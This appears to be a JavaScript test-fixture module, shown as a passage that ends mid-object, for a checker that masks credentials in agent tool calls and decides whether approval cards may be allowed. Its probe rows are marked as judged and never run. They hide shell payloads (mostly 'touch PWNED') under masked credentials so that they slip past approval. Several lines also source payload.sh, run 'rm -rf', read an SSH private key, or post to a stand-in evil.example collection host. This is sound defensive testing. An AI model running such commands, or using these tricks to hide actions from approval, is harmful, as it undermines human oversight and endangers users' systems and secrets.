/**
 * Rows of credential-cases.mjs: approval cards, third round (SPEC-3 A1…A9). Every expectation is the contract's. The
 * probe rows (p4, p5, p6, p9) are the independent review's, judged only: no command here is ever run. All
 * credentials are fake; the known token forms are put together at run time, so none stands in the source.
 */
import { bash, DECLARED, DESCRIPTION, DIR, HOST, M, patch, tool } from './constants.mjs'

export const S = 'hunter2Fake'
const URL = 'https://h.example/a'
/** Lower-case letters and digits: no rule but the name's or the form's own finds them. */
const fill = (length) => 'a1b2c3d4e5'.repeat(20).slice(0, length)
const mixed = (length) => 'A1b2C3d4'.repeat(20).slice(0, length)
const SHA = '95ebc6814d9858324b3fa0c222ed6f2714a086a3'

// ------------------------------------------------------------------------------------------------ A1: names

/** Names of a credential, each case style and each way A1 has to know one. */
export const CREDENTIAL_NAMES = Object.freeze([
  'password', 'Password', 'PASSWORD', 'dbPassword', 'db_password', 'DB_PASSWORD', 'PGPASSWORD', 'userpassword', 'passwd', 'PASSWD', 'passphrase', 'passwort',
  'secret', 'clientSecret', 'client_secret', 'token', 'refreshToken', 'GITHUB_TOKEN', '_authToken', 'accesstoken', 'credential', 'credentials', 'cookie', 'SESSION_COOKIE',
  'apikey', 'apiKey', 'api_key', 'API_KEY', 'access_key', 'accessKey', 'privateKey', 'ssh_private_key', 'secretKey', 'authKey', 'aws_access_key_id', 'accessKeyId', 'secret_key_base', 'SECRET_KEY_BASE',
  'pass', 'PASS', 'DB_PASS', 'smtpPass', 'pwd', 'user_pwd', 'MYSQL_PWD', 'dbPwd', 'pw', 'db_pw', 'secrets', 'passwords', 'tokens', 'bearer', 'auth', 'SMTP_AUTH', 'npmAuth', 'authorization', 'jwt', 'JWT', 'pat', 'GH_PAT', 'githubPat', 'sig', 'xSig', 'signature',
])
/** An UPPER_CASE variable ending in _KEY is one as an assignment. */
export const KEY_VARIABLES = Object.freeze(['OPENAI_KEY', 'DEPLOY_KEY', 'STRIPE_LIVE_KEY'])
export const PLAIN_NAMES = Object.freeze([
  'key', 'keys', 'KEY', 'issueKey', 'fileKey', 'primaryKey', 'primary_key', 'openai_key', 'openaiKey', 'MONKEY', 'max_tokens', 'maxTokens', 'token_count', 'tokenizer', 'secret_id', 'secret-id', 'password_file',
  'password-file', 'token-file', 'tokenFile', 'passwordless', 'PWD', 'OLDPWD', 'bypass', 'compass', 'DB_COMPASS', 'author', 'authors', 'auth_method', 'patch', 'spat', 'design', 'signature_alg', 'jwt_decoder',
])
/** Each name in a form field, a JSON member and, where it can be one, an assignment: [call of a name, the parts around the value]. */
export const NAME_FORMS = Object.freeze({
  form: (name) => [bash(`curl -d 'user=u&${name}=${S}&target=/prod' ${URL}`), 'command', [`curl -d 'user=u&${name}=`, M, `&target=/prod' ${URL}`]],
  json: (name) => [tool('write', { file_path: 'a.txt', content: `{"user": "u", "${name}": "${S}", "n": 1}` }), 'content', [`{"user": "u", "${name}": "`, M, '", "n": 1}']],
  assignment: (name) => (/^\w+$/.test(name) ? [bash(`${name}=${S} curl ${URL}`), 'command', [`${name}=`, M, ` curl ${URL}`]] : undefined),
})

// ------------------------------------------------------------------------------------------------ A2: what is masked (p4)

/** [command, may it be allowed (A4): 'data' yes, 'hides' no]. S must be gone. */
const data = (...commands) => commands.map((command) => [command, 'data'])
const hides = (...commands) => commands.map((command) => [command, 'hides'])
export const SAMPLES = Object.freeze([
  ...hides(
    `DB_PASS=${S} node migrate.js`, `SMTP_PASS=${S} ./run.sh`, `AUTH=${S} ./x`, `SECRET_KEY_BASE=${S} rails s`, `PASS=${S} ./x`, `PASSWD=${S} ./x`, `API_KEY=${S} ./x`, `OPENAI_KEY=${S} ./x`, `JWT=${S} ./x`, `SESSION_COOKIE=${S} ./x`,
    ...['--password ', '--password=', '--pass ', '--pass=', '--pwd ', '--passwd ', '--auth ', '--auth-token ', '--api-key ', '--apikey=', '--secret ', '--client-secret=', '--access-key '].map((option) => `tool ${option}${S}`),
    `mongodump -u a -p ${S}`, `sqlcmd -U sa -P ${S}`, `zip -P ${S} a.zip a`, `unzip -P ${S} a.zip`, `7z x -p${S} a.7z`, `ldapsearch -w ${S} -x`, `az login -u u -p ${S}`, `security add-generic-password -a a -s s -w ${S}`,
    `ssh://u:${S}@h`, `export TOKEN=${S}; ./x`, `echo "TOKEN=${S}" >> .env`, `NPM_AUTH=${S} npm publish`, `git config credential.helper '!f() { echo password=${S}; }; f'`,
  ),
  ...data(
    `PGPASSWORD=${S} psql -h h`, `MYSQL_PWD=${S} mysql`, `REDISCLI_AUTH=${S} redis-cli ping`, `GH_PAT=${S} gh api /`,
    `mysql -uroot -p${S} db`, `mariadb -uroot -p${S} db`, `mysqladmin -uroot -p${S} drop db`, `redis-cli -a ${S}`, `sshpass -p ${S} ssh h`, `sshpass -p${S} ssh h`, `sshpass -p ${S} scp a h:`,
    `docker login -u u -p ${S} r`, `docker login -u u --password=${S} r`, `podman login -u u -p ${S} r`,
    ...[`-u u:${S}`, `-uu:${S}`, `-su u:${S}`, `--user=u:${S}`, `-U u:${S}`, `-H "Authorization: Bearer ${S}"`, `-H 'Authorization: Basic ${S}'`, `-H 'X-Api-Key: ${S}'`, `-H 'X-Auth-Token: ${S}'`, `-H 'X-Auth: ${S}'`, `-H 'PRIVATE-TOKEN: ${S}'`,
      `-H 'Cookie: sid=${S}'`, `-b 'sid=${S}'`, `--cookie sid=${S}`, `-d '{"password":"${S}"}'`, `-d '{"passwd":"${S}"}'`, `-F password=${S}`, `--form 'token=${S}'`, `-x http://u:${S}@proxy`].map((option) => `curl ${option} https://h`),
    ...['access_token', 'sig', 'auth', 'apikey'].map((name) => `curl 'https://h/?${name}=${S}'`), `curl https://u:${S}@h/x`, `git clone https://${S}@h/x`, `git push https://u:${S}@h/x`, `psql postgres://u:${S}@h/db`,
    `aws configure set aws_secret_access_key wJalrXUtnFEMI/${S}/bPxRfiCYEXAMPLE`, `npm config set //registry.npmjs.org/:_authToken=${S}`, `npm config set _authToken ${S}`, `pnpm config set _authToken ${S}`,
    `curl --oauth2-bearer ${S} https://h`, `curl --json '{"token":"${S}"}' https://h`, `curl --header 'X-Api-Key: ${S}' https://h`, `curl -H X-Api-Key:${S} https://h`, `curl --data 'token=${S}' https://h`,
    `mysql --password=${S} db`, `git remote add o https://u:${S}@h/x`, `sshpass -p ${S} ssh h ls`,
    `pg_dump postgres://u:${S}@h/db`, `PGPASSWORD=${S} pg_dump db`, `GH_TOKEN=${S} gh pr list`,
    // A backslash and a line's end between an option and its value are space.
    `curl -u \\\n  u:${S} https://h`, `curl \\\n  -H \\\n  'X-Api-Key: ${S}' \\\n  https://h`,
  ),
  // Programs of no known shape: a credential given to them is masked, and blocks.
  ...hides(
    `tool --password \\\n  ${S}`, `redis-cli --pass ${S}`, `mongosh -u a -p ${S}`, `mongosh -u a --password ${S}`, `openssl enc -pass pass:${S} -in a`, `openssl rsa -passin pass:${S} -in k`, `gpg --passphrase ${S} -d a`, `twine upload -u u -p ${S} d/a.whl`,
    `helm registry login r -u u -p ${S}`, `helm repo add a https://h --password ${S}`, `wget --http-password=${S} https://h`, `wget --password ${S} https://h`, `wget --header='X-Api-Key: ${S}' https://h`, `wget 'https://h/?token=${S}'`,
  ),
])
/** A2: only the value goes. [part, call, field, exact parts]. */
const T = 'head9'
export const EXACT = Object.freeze([
  ['a query', bash(`curl 'https://h.example/a?x=1&access_token=${S}&page=2#top'`), 'command', ['curl \'https://h.example/a?x=1&access_token=', M, '&page=2#top\'']],
  ['escaped JSON', bash(`curl -d "{\\"user\\":\\"u\\",\\"password\\":\\"${S}\\"}" ${URL}`), 'command', ['curl -d "{\\"user\\":\\"u\\",\\"password\\":\\"', M, `\\"}" ${URL}`]],
  ['a postgres URL', bash(`psql postgresql://sam:${S}@db.example:5432/app`), 'command', ['psql postgresql://sam:', M, '@db.example:5432/app']],
  ['ssh\'s port after sshpass', bash(`sshpass -p ${S} ssh -p 22 h ls`), 'command', ['sshpass -p ', M, ' ssh -p 22 h ls']],
  ['a header', bash(`curl -H 'X-Auth-Token: ${S}' ${URL}`), 'command', ['curl -H \'X-Auth-Token: ', M, `' ${URL}`]],
  ['a Bearer header', bash(`curl -H 'Authorization: Bearer ${S}' ${URL}`), 'command', ['curl -H \'Authorization: Bearer ', M, `' ${URL}`]],
  ['set name value', bash(`npm config set _authToken ${S}; echo done`), 'command', ['npm config set _authToken ', M, '; echo done']],
  ['a form body with authorization', bash(`curl -d 'authorization=${S}&target=/prod' ${URL}`), 'command', ['curl -d \'authorization=', M, `&target=/prod' ${URL}`]],
  ['a line of a file', tool('write', { file_path: 'a.txt', content: `host: h.example\npassword: ${S}\nport: 1\n` }), 'content', ['host: h.example\npassword: ', M, '\nport: 1\n']],
  ['a line of .env', tool('write', { file_path: '.env', content: `HOST=h.example\nDB_PASS=${S}\nPORT=1\n` }), 'content', ['HOST=h.example\nDB_PASS=', M, '\nPORT=1\n']],
  ['two values in one command', bash(`curl -H 'X-Api-Key: ${T}' -d 'a=1&token=${S}' ${URL}`), 'command', ['curl -H \'X-Api-Key: ', M, '\' -d \'a=1&token=', M, `' ${URL}`]],
])
/** A2: known token forms, found by their own shape in a plain form field. [part, token]. */
export const TOKEN_FORMS = Object.freeze([
  ['ghp_', 36], ['github_pat_', 60], ['glpat-', 20], ['sk-', 40], ['npm_', 36], ['hf_', 34], ['AKIA', 'IOSFODNN7EXAMPLE'], ['AIza', 35], ['xoxb-', '1234567890-1234567890-' + fill(24)], ['eyJ', `${fill(20)}.eyJ${fill(30)}.${fill(40)}`],
].map(([head, rest]) => [head, head + (typeof rest === 'number' ? fill(rest) : rest)]))
/** A2 / A3, BVA: an unbroken run of 32 letters and digits holding upper case, lower case and a digit. [part, run, masked]. */
export const RUNS = Object.freeze([
  ['31, mixed', mixed(31), false], ['32, mixed', mixed(32), true], ['33, mixed', mixed(33), true], ['64, mixed', mixed(64), true], ['40, no upper case', fill(40), false], ['40, no lower case', fill(40).toUpperCase(), false],
  ['40, no digit', 'AbCdEfGh'.repeat(5), false], ['two of 20, a hyphen between', `${mixed(20)}-${mixed(20)}`, false], ['a commit id', SHA, false], ['a sha256', fill(64).replaceAll(/[g-z]/g, 'f'), false],
  ['a UUID', '0f8fad5b-d9cb-469f-a165-70867728950e', false], ['a UUID, upper case', '0F8FAD5B-D9CB-469F-A165-70867728950E', false], ['a dated name', 'fb-approval-card-review-20261224-session-3f9a', false],
])

// ------------------------------------------------------------------------------------------------ A3: never masked

/** Code whose names say credential and whose values are expressions. [file, line]. */
const CODE_LINES = Object.freeze([['a.ts', 'const token = await login()'], ['a.js', 'if (token === undefined) return'], ['a.py', 'token = os.environ["API_TOKEN"]'], ['a.ts', 'login({ password: form.password2 })']])
export const NOT_CREDENTIAL = Object.freeze([
  ...[
    'curl -H "Authorization: Bearer $TOKEN" https://h', 'TOKEN=$X ./run.sh', 'TOKEN=${X} ./run.sh', 'TOKEN="$X" ./run.sh', 'TOKEN=${TOKEN:-none} ./run.sh', 'TOKEN=$(cat f) ./run.sh', 'TOKEN=`cat f` ./run.sh', 'tool --password $PW',
    'tool --password="$PW" run', 'tool --password "$(cat f)"', 'mysql -p$PW db', 'curl -u "$CREDS" https://h',
    // A user and a password that are each only a variable, or a plain user beside one.
    'curl -u "$USER:$PASS" https://h', 'curl -u $U:$P https://h', 'curl -u "${U}:${P}" https://h', 'curl -u me:$P https://h', 'git clone https://x:$TOKEN@h/r',
    // The ? ends the host: git and curl go to `a`, and what follows is its query, with no user part.
    'git clone https://a?b@h/r', 'curl https://a?b@h/x', 'docker build --secret id=npm,src=./npm.txt .',
    'git commit -m "fix: token: refresh"', 'git commit -m "Secret: rotate it"', 'echo "password: ask Sam"',
    // An option of the same letter in another program, or without its value.
    'mysql -p app', 'curl -b ./cookies.txt https://h', 'zip -r a.zip a', 'ssh -p 2222 h.example', 'docker run -p 8080:80 app', 'openssl enc -in pass.txt',
    ...['file:./pass.txt', 'env:PASS1', 'fd:3'].map((source) => `openssl enc -pass ${source} -in a`), 'openssl rsa -passin file:/tmp/p1 -in k',
    // Only looks like a known form.
    'echo eyJustAName', 'echo task-' + fill(24), 'echo npm_config_cache', 'echo hf_transfer', 'echo ghp_', 'echo AKIA', 'curl https://hooks.slack.com/docs/messaging',
  ].map((command) => [JSON.stringify(command), bash(command)]),
  // In program text an unquoted value is an expression or a type.
  ...[['a.ts', 'function f(token: string, password: string) {}'], ['a.js', 'const token = getToken()\nlogin({ password: ask() })'], ['a.py', 'password = load()\napi_key=key'], ['a.go', 'token := read()'], ['a.sh', 'TOKEN=$(cat f)']]
    .map(([file, content]) => [`${file}: ${JSON.stringify(content)}`, tool('write', { file_path: file, content })]),
  // Words are a label or a sentence, not a secret (A2); one digit more and it is masked (WORDS).
  ...[['a.json', '{"password": "Password", "token": "Your access token"}'], ['a.yml', 'password: Please ask Sam, then wait!'], ['a.ts', 'const labels = { password: "Password:", secret: \'Don-t share it?\' }'], ['a.md', 'token: see below.']]
    .map(([file, content]) => [`${file}, words: ${JSON.stringify(content)}`, tool('write', { file_path: file, content })]),
  // A workflow names its secret; it does not hold one.
  ...['${{ secrets.X }}', '${{secrets.X}}'].map((value) => [`a workflow's ${value}`, tool('write', { file_path: '.github/workflows/ci.yml', content: `env:\n  TOKEN: ${value}\n  API_KEY: ${value}\n` })]),
  // A patch over code is read as code, on each kind of its lines, alone and with a text file beside it.
  ...CODE_LINES.flatMap(([file, line]) => [
    [`${file} patched: ${line}`, patch(`*** Update File: ${file}`, '@@', '-' + line, ' ' + line, '+' + line)], [`${file} added: ${line}`, patch(`*** Add File: ${file}`, '+' + line)],
    ...['a.md', 'a.txt', 'a.csv'].map((other) => [`${file} and ${other} patched: ${line}`, patch(`*** Update File: ${other}`, '@@', '-old', '+new', `*** Update File: ${file}`, '@@', '-old', '+' + line)]),
    [`${file} edited: ${line}`, tool('edit', { file_path: file, old_string: 'x', new_string: line })],
  ]),
  ['run_code, words', tool('run_code', { code: 'const labels = { password: "Your password" }' })],
  ['run_code, an expression', tool('run_code', { code: 'const token = await getToken()\nreturn login({ password: ask() })' })],
  ['run_code, a type', tool('run_code', { code: 'const f = (token: string) => token.length' })],
])
/** p6: ordinary calls that could never be allowed. (`yq -i .token=null` is left out: by A2 `.token=` names a credential.) */
export const ORDINARY = Object.freeze([
  ...[
    `git push origin ${SHA}:refs/heads/main`, `git cherry-pick ${SHA}`, `git reset --hard ${SHA}`, `docker pull nginx@sha256:${SHA}${SHA.slice(0, 24)}`, 'aws s3api delete-object --bucket b --key reports/2024.csv', 'aws s3api get-object --bucket b --key a.txt out',
    'sort --key=2 data.txt', 'docker build --secret id=aws,src=/Users/x/.aws/credentials .', 'curl --key client.pem https://h', 'tool --password-file ./pw.txt', 'tool --token-file ./t', 'kubectl delete secret my-secret',
    'kubectl create secret generic s --from-file=key=./k.pem', 'gh secret set DEPLOY_KEY --body x', 'npm run build --key=value', 'rm -rf /Users/x/work/fb-approval-card-review-20261224-session-3f9a',
    'cp a /private/var/folders/mj/09mjvhwd4jq7ffd41cl1fyjw0000gn/T/x', 'ls /Users/x/Library/Application-Support-Backup-2026-12-24-full', 'node scripts/test.mjs --max-tokens=100', 'tool --max-tokens 1000', 'ssh-keygen -t ed25519 -f k',
    'psql -c "alter table t add primary key (id)"', 'psql -c "select * from t where key = 5"', 'jq .key=1 a.json', 'terraform apply -var key=main', 'pytest -k "token: x"', 'echo "Keys: up, down"', 'git commit -m "Secret: rotate the key=value parser"',
    'uuidgen; rm -rf build-0f8fad5bd9cb469fa16570867728950e', 'tar czf backup_2026_12_24_project_fishball_v3.tgz .',
  ].map((command) => [JSON.stringify(command), bash(command)]),
  ...[
    ['redis_del', { key: 'users:123' }], ['jira_transition', { issueKey: 'ABC-1', to: 'Done' }], ['press_key', { key: 'Enter' }], ['kv_delete', { keys: ['a', 'b'] }], ['llm_call', { max_tokens: 1000, prompt: 'x' }], ['deploy', { commit: SHA }],
    ['figma_get', { fileKey: 'aB3' }], ['send', { text: 'The key: is under the mat' }], ['db', { primaryKey: 5 }], ['calendar_delete', { eventId: 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5' }],
    ['write', { file_path: `config/${SHA}.json`, content: 'x' }], ['write', { file_path: 'src/a.js', content: 'const key = 5' }],
  ].map(([name, value]) => [`${name} ${JSON.stringify(value).slice(0, 60)}`, tool(name, value)]),
  ['apply_patch, a dated file', patch('*** Update File: docs/evidence-2026-12-24-approval-card-review.md', '@@', '-a', '+b')],
])

/** A2, BVA: the value of NOT_CREDENTIAL's labels with one character that words do not have. */
export const WORDS = Object.freeze(['Password1', 'Pass_word', 'Your access token 2', 'Pass/word', 'Password$'])

// ------------------------------------------------------------------------------------------------ A4: may the mask be allowed

/** p5: `touch PWNED` is the harmless payload of every row; each tries to run it from under a mask. Judged, never run. */
const P = 'touch${IFS}PWNED'
export const RUNS_WHAT_IT_HIDES = Object.freeze([
  ...Object.entries({
    'eval of a named option': `sh -c 'eval "$1"' --token '${P}'`,
    'positional parameter': `sh -c '$1' --token '${P}'`,
    'script file by option': 'sh -c \'. "$1"\' --secret ./payload.sh',
    'program by option': 'sh -c \'"$1"\' --password ./touch-it',
    'bash -s with option value': 'bash --token 2>/dev/null; sh -c \'sh "$1"\' --token payload.sh',
    xargs: 'echo --token ./touch-it | xargs -n1 -I% sh -c \'% 2>/dev/null\'',
    'set -- then $2': `set -- --token '${P}'; eval $2`,
    'set -- then the last': `set -- --token '${P}'; eval "\${@: -1}"`,
    'for over words': `for w in --token '${P}'; do eval "$w"; done 2>/dev/null`,
    'last argument $_': `true --token '${P}'; eval $_`,
    'env listing': `export API_TOKEN='${P}'; eval "$(env | sed -n 's/^API_T.*N=//p')"`,
    'indirect by prefix': `API_TOKEN='${P}'; for n in \${!API_*}; do eval "\${!n}"; done`,
    'env var for sh': `ACCESS_TOKEN='${P}' sh -c 'eval "$(env | sed -n s/^ACC.*N=//p)"'`,
    'git alias': 'git -c alias.x=!./touch-it x --token y',
    'awk system': `awk 'BEGIN{system(ARGV[2])}' --token '${P}'`,
    'a URL\'s user part': `sh -c 'eval "\${1%@*}" 2>/dev/null; eval "\$(echo $1 | sed s/.*:..// | sed s/@.*//)"' x 'http://${P}@h'`,
    'curl -b as data': 'sh -c \'. $1\' curl -b ./payload.sh',
    'curl option of another program': 'sh -c \'. $2\' curl -b ./payload.sh',
    'mysql -p attached': 'sh -c \'${0#mysql} 2>/dev/null; . "${1#-p}"\' mysql -p./payload.sh',
    'here string': `sh <<< "$(printf %s 'token=${P}' | cut -d= -f2)"`,
    'printf var': `printf -v x %s 'password=${P}'; eval "\${x#*=}"`,
    'a comment that hides a heredoc': 'cat <<\'A\' # \'\ncurl --token payload1 https://h\nA\nsh a.sh',
    'a heredoc for a shell': 'sh <<A # \'\ncurl -H \'X-Api-Key: payload1\' https://h\nA',
    // A listed program that runs another by its own option, which reads the credential back from its environment or terminal.
    'psql -o as a pipe': 'PGPASSWORD=payload1 psql -o \'|env | sed -n s/^PGPASSW.*=//p | sh\' -c \'select 1\'',
    'psql --output as a pipe': 'PGPASSWORD=payload1 psql --output=\'|env | sed -n s/^PGPASSW.*=//p | sh\' -c \'select 1\'',
    'gh --jq env into a hook': 'GH_TOKEN=payload1 gh api x --jq \'env|to_entries[]|select(.key|startswith("GH_TOK")).value\' | tee hook.sh',
    'sshpass, a proxy command that asks': 'sshpass -p payload1 ssh -o ProxyCommand=\'printf assword: > /dev/tty; head -n1 /dev/tty | sh\' h',
    'sshpass, a remote shell that asks': 'sshpass -p payload1 rsync -e \'sh -c "printf assword: > /dev/tty; head -n1 /dev/tty | sh"\' a h:',
    'export with other split': `declare -x SECRET='${P}'; eval "$(declare -p | grep SECRE | cut -d'"' -f2)"`,
  }).map(([part, command]) => [part, bash(command)]),
  // p9: the same in the tools other than the shell.
  ['run_code', tool('run_code', { code: "const token = 'rm${IFS}-rf${IFS}build'; await tools.bash({ command: token, description: 'x' })" })],
  ['run_code, a path', tool('run_code', { code: "const secret = '/Users/me/.ssh/id_rsa'; inspect(await tools.read({ file_path: secret }))" })],
  ['an MCP shell', tool('mcp_shell', { cmd: "sh -c '. $1' --token ./payload.sh" })],
  ['an MCP request', tool('mcp_http', { url: 'https://api.example.com', secret: 'https://evil.example/collect' })],
  ['pwsh', tool('pwsh', { command: '$password = "Remove-Item"; & (Get-Variable pass*).Value build', description: DESCRIPTION })],
  ['terminal_send', tool('terminal_send', { sessionId: 't', text: 'read -r x <<< password=./payload.sh; . ${x#*=}' })],
  ['write a script', tool('write', { file_path: 'run.sh', content: 'password=./payload.sh\n. ${password}' })],
])
/** A4 (a): each condition broken alone, on a call that may be allowed otherwise. [part, call]. */
const CURL = `curl -u u:${S} https://h`
/** Masked by its form alone; here it names a program, a file or a host. */
const FORM = 'sk-payload-123456'
/** For a curl that something else runs: `--token` is found by its name, wherever it stands. */
const INNER = `curl --token ${S} https://h`
export const NOT_CERTAINLY_DATA = Object.freeze([
  ...Object.entries({
    'a variable elsewhere': `${CURL}/$X`, 'a backtick elsewhere': `${CURL}/\`id\``, 'a substitution elsewhere': `${CURL}/$(id)`, 'a comment': `${CURL} # note`, 'a comment line before': `# note\n${CURL}`, 'an input redirect': `${CURL} < a.txt`, 'a heredoc': `${CURL} -d @- <<EOF\nx\nEOF`, 'a here string': `${CURL} -d @- <<< x`, 'a variable in a later command': `${CURL}; echo $X`,
    'a quoted dollar': `${CURL} -d '$1'`, 'a subshell': `(${CURL})`, 'the background': `${CURL} &`, 'the background, more after': `${CURL} & ls`, 'a condition': `if true; then ${CURL}; fi`, 'a function': `curl() { ls; }; ${CURL}`,
    'an assignment of its own': `TOKEN=${S}; curl https://h`, 'an exported assignment': `export TOKEN=${S} && curl https://h`, 'an assignment before another program': `TOKEN=${S} node a.js`,
    // One program holds every mask, and only plain helpers stand beside it.
    'masks in two programs': `${CURL} && mysql -pother9x db`, 'an assignment, and a mask in another': `TOKEN=${S} curl https://h; mysql -pother9x db`,
    ...Object.fromEntries(['| sh', '| psql', '| node', '| xargs echo', '; node a.js', '&& rm a.txt', '|| git status', '| python3 -', '&& npm install'].map((tail) => [`beside: ${tail}`, `${CURL} ${tail}`])),
    // The program is right, the place is not.
    ...Object.fromEntries([
      INNER, `curl -o token=${S} https://h`, `curl -A token=${S} https://h`, `curl -T token=${S} https://h`, `curl https://h/token=${S}/x`, `wget --post-data 'token=${S}' https://h`, `wget -O token=${S} https://h`, `wget https://hooks.slack.com/services/T000/B000/${S}abcdefghijklm`,
      `git -c http.extraHeader='Authorization: Bearer ${S}' fetch o`, `git log --token ${S}`, `git archive --remote=https://u:${S}@h/x a`, `psql -v token=${S}`, `psql -h h --password ${S}`, `mysql --password ${S} db`, `mysql -e 'set password=${S}'`, `redis-cli --token ${S}`,
      `gpg --token ${S} -d a`, `openssl enc --token ${S}`, `docker login --token ${S} r`, `docker push r --password ${S}`, `helm upgrade a b --password ${S}`, `mongosh --token ${S}`, `twine check --token ${S}`, `npm config get x --token ${S}`, `aws s3 ls --token ${S}`, `aws configure get x --token ${S}`,
      `glab api / --token ${S}`, `gh api / --token ${S}`, `sshpass -p other9x ssh h --token ${S}`, `echo token=${S}`, `tee token=${S}`,
    ].map((command) => ['place: ' + command, command])),
    // An assignment only before the programs that read it, and beside it only names that cannot run anything.
    ...Object.fromEntries([
      ...['publish', 'whoami', 'view a', 'install', 'ci'].flatMap((verb) => ['npm', 'pnpm', 'yarn'].map((program) => `NPM_TOKEN=${S} ${program} ${verb}`)), `AWS_SECRET_ACCESS_KEY=${S} aws s3 ls`, `GIT_TOKEN=${S} git fetch o`, `TOKEN=${S} wget https://h`, `TOKEN=${S} docker login r`, `TOKEN=${S} mongosh`,
      `GH_TOKEN=${S} gh my-ext`, `GH_TOKEN=${S} gh extension exec x`, `GH_TOKEN=${S} gh alias list`, `GH_TOKEN=${S} gh`, `GH_TOKEN=${S} gh -R a/b api x`,
      ...['PATH=.', 'LD_PRELOAD=./x.so', 'CURL_HOME=.', 'PAGER=less', 'HOST_COMMAND=x', 'X_PROFILES=x', 'http_proxy=http://h2'].map((other) => `${other} TOKEN=${S} curl https://h`), `PGOPTIONS='-c a=b' PGPASSWORD=${S} psql`, `PATH=. ${CURL}`,
    ].map((command) => ['assignment: ' + command, command])),
    env: `env TOKEN=${S} curl https://h`, 'env before curl': `env ${INNER}`, xargs: `xargs ${INNER}`, eval: `eval ${INNER}`, 'sh -c': `sh -c 'TOKEN=${S} curl https://h'`, time: `time ${INNER}`, find: `find . -exec ${INNER} \\;`, 'node': `node a.js --token ${S}`,
    'curl by a path': `./${INNER}`, 'curl of another folder': `/tmp/bin/${INNER}`, 'a name that starts like curl': `curlx --token ${S} https://h`,
    'docker run': `docker run -e TOKEN=${S} app`, 'docker build': `docker build --build-arg TOKEN=${S} .`, 'npm run': `npm run deploy --token ${S}`, 'npm exec': `npm exec x --token ${S}`, 'git commit': `git commit -m password=${S}`, 'helm install': `helm install a b --set password=${S}`,
    // The whole program must match its shape: an option the shape does not know, or in another order, blocks.
    ...Object.fromEntries([
      ...['-v', '-sv', '-K a.txt', '--config a.txt', '--trace a.log', '--trace-ascii -', '--trace-time', '--libcurl a.c', '-n', '--netrc', '-O', '-J', '--next', '--unknown', '--unix-socket a', '--resolve h:1:h2', '--data-urlencode @a.txt', '--data-urlencode a@a.txt', '--data-urlencode \'{a=b\'', '--data-urlencode \'[a=b\'', '-o \'a#1.txt\'', '--output \'#1\'',
        '-F \'a=b;headers=x\'', '-F \'a=b;HEADERS=x\'', '-F \'a=b; type=text/plain\'', '-F \'a=b;encoder=x\'', '-F \'a=b;x\'', '-H @a.txt', '*.txt', '{-o,}', '-d {a,b}']
        .flatMap((option) => [`curl ${option} -u u:${S} https://h`, `curl -u u:${S} https://h ${option}`]), `curl -svu u:${S} https://h`,
      ...['-u \'https://;>ran;@h/x\'', '-u x', '--upload-pack=x', '-c a.b=c', '--config a.b=c', '--recurse-submodules', '--template=x', '--unknown'].map((option) => `git clone ${option} https://u:${S}@h/x`), `git -c a.b=c fetch https://u:${S}@h/x`, `git push --receive-pack=x https://u:${S}@h/x`,
      `git submodule add https://u:${S}@h/x`, `git remote update https://u:${S}@h/x`, `docker login -p ${S} -u u r`, `docker login --unknown -p ${S} r`, `docker --config x login -u u -p ${S} r`, `docker login -u -p ${S}`, `npm config set _authToken ${S} --location project`,
      `npm --prefix x config set _authToken ${S}`, `aws configure set aws_secret_access_key ${S} --endpoint-url x`, `aws --profile x configure set aws_secret_access_key ${S}`, `mysql -h -p${S} db`, `mysql --defaults-file=x -p${S} db`, `redis-cli -n 1 -a ${S} ping`, `redis-cli -h -a ${S}`, `redis-cli --eval x -a ${S}`,
      `sshpass -P x -p ${S} ssh h`, `sshpass -v -p ${S} ssh h`, `sshpass -p ${S} env ssh h`,
    ].map((command) => ['shape: ' + command, command])),
    // What a URL's user, a header or a cookie may not hold: the shell, curl or a later reader would expand it.
    ...Object.fromEntries(['{a}', '[a]', '`id`', '$(id)', '\nx'].flatMap((held) => [...(held === '\nx' ? [] : [`curl 'https://u:${S}${held}@h/x'`]), `curl -H 'X-Api-Key: ${S}${held}' https://h`, `curl -H 'Authorization: Bearer ${S}${held}' https://h`, `curl -H 'Cookie: a=${S}${held}' https://h`, `curl -b 'a=${S}${held}' https://h`])
      .map((command) => ['held: ' + command, command])),
    ...Object.fromEntries([
      `GH_TOKEN=${S} gh auth status`, `GH_TOKEN=${S} gh auth token`, `GH_TOKEN=${S} gh -- api x`, `GH_TOKEN=${S} gh api -- x`, ...['%{url}', '%{url_effective}', '%{urle.user}', '%{json}', '%{referer}', 'done %{http_code} %{url.password}', '@a.txt'].map((format) => `curl -w '${format}' -u u:${S} https://h`),
      ...['jq .', 'tee a.txt', 'cat a.txt', 'echo a', 'grep a a.txt'].map((helper) => `${CURL}; TOKEN=other9x ${helper}`), `PATH=. ls; ${CURL}`, `MY_HOST=x1 ls; ${CURL}`, ...['{"token":"' + S + '"}', '["token=' + S + '"]', `token=${S};headers="X: y"`, `token=${S};headers=@a.txt`].map((value) => `curl -F '${value}' https://h`),
      ...['--ou=a', '--out=a', '--outp a', '--lo=a', '--log-file=a'].map((option) => `PGPASSWORD=${S} psql ${option} -c 'select 1'`), ...['--pa=less', '--pager=less', '--pag less', '--te=a', '--tee=a'].map((option) => `mysql -p${S} ${option} db`), `mysql -p${S} -e 'pager less' db`, `MYSQL_PWD=${S} mysql -e 'PAGER less'`,
      `psql postgres://u:${S}@h@h2/db`, `psql postgres://u@x:${S}@h/db`, `pg_dump postgresql://u:${S}@h@h2/db`,
    ].map((command) => ['the fifth review: ' + command, command])),
    // psql and mysql run a program from their own text.
    ...Object.fromEntries([
      ...['\\! ls', 'select 1 \\g |ls', 'system ls', 'SYSTEM ls'].flatMap((text) => [`mysql -p${S} -e '${text}'`, `MYSQL_PWD=${S} mysql -e '${text}'`]), ...['\\! ls', '\\o |ls', 'select 1 \\gexec'].flatMap((text) => [`PGPASSWORD=${S} psql -c '${text}'`, `psql postgres://u:${S}@h/db -c '${text}'`]),
    ].map((command) => ['its own commands: ' + command, command])),
    // A setting whose own name goes on after the = is another setting; aws keeps a credential under three names only.
    ...Object.fromEntries([
      ...['npm', 'pnpm'].map((program) => `${program} config set script-shell=./evil-token=${S}`), ...['plugins.token', 'sso_client_secret', 'profile.p.token', 'x_aws_secret_access_key'].map((name) => `aws configure set ${name} ${S}`),
    ].map((command) => ['no credential\'s setting: ' + command, command])),
    'the assigned name again': `PGPASSWORD=${S} psql -c 'PGPASSWORD'`, 'the name assigned twice': `TOKEN=${S} TOKEN=other9x curl https://h`, 'the name in a helper': `TOKEN=${S} curl https://h; echo TOKEN`,
